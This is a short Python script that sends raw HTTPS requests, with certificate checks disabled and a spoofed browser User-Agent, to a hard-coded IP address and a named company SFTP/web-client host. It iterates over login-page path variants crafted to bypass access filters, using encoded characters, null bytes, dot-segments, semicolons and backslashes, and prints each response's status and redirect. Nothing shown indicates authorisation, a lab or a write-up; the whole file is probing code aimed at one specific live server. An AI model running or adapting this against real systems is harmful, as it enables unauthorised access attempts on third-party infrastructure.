import socket, ssl

IP = '65.82.130.38'; HOST = 'sftp.storedvalue.com'

def rawreq(path, method='GET', headers=None, body=b'', tmo=6):
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((IP, 443), timeout=tmo)
    s = ctx.wrap_socket(raw, server_hostname=HOST); s.settimeout(tmo)
    hs = [('Host', HOST),
          ('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'),
          ('Accept', 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'),
          ('Accept-Language', 'en-US,en;q=0.9'),
          ('Connection', 'close')]
    if headers: hs = headers
    req = method + ' ' + path + ' HTTP/1.1\r\n' + ''.join('%s: %s\r\n' % (k, v) for k, v in hs) + '\r\n'
    s.sendall(req.encode() + body)
    d = b''
    while True:
        try: c = s.recv(65536)
        except Exception: break
        if not c: break
        d += c
        if len(d) > 300000: break
    s.close()
    head, _, b = d.partition(b'\r\n\r\n')
    return head, b

paths = [
    '/Login.xhtml', '/login.xhtml', '/Dashboard.xhtml', '/index.xhtml', '/index.jsf',
    '/javax.faces.resource/theme.css.xhtml?ln=primefaces-aristo',
    '/webclient/Login.faces', '/webclient/login', '/webclient/Login',
    '/webclient/Login.htm', '/webclient/Login.jsp', '/webclient/login.html',
    '/webclient/Logi%6e.xhtml', '/webclient/%6cogin.xhtml',
    '/webclient/login.xhtml%00', '/webclient/login.xhtml%3f',
    '/webclient/login.xhtml%23', '/webclient/Login.xhtml?...',
    '/webclient/./Login.xhtml', '/webclient/%2e/Login.xhtml',
    '/webclient//Login.xhtml', '/webclient%2fLogin.xhtml', '/webclient/Login.xhtml;',
    '/webclient/Login.xhtml;jsessionid=123', '/webclient\\Login.xhtml',
]
for p in paths:
    try:
        h, b = rawreq(p)
        lines = h.split(b'\r\n'); st = lines[0].decode('latin1') if lines else '?'
        loc = ';'.join(l.decode('latin1')[:70] for l in lines if l.lower().startswith(b'location:'))
        print('%s -> %s %s len=%d %r' % (p[:55], st[:36], loc, len(b), b[:60]))
    except Exception as e:
        print('%s ERR %s %s' % (p[:55], type(e).__name__, str(e)[:40]))
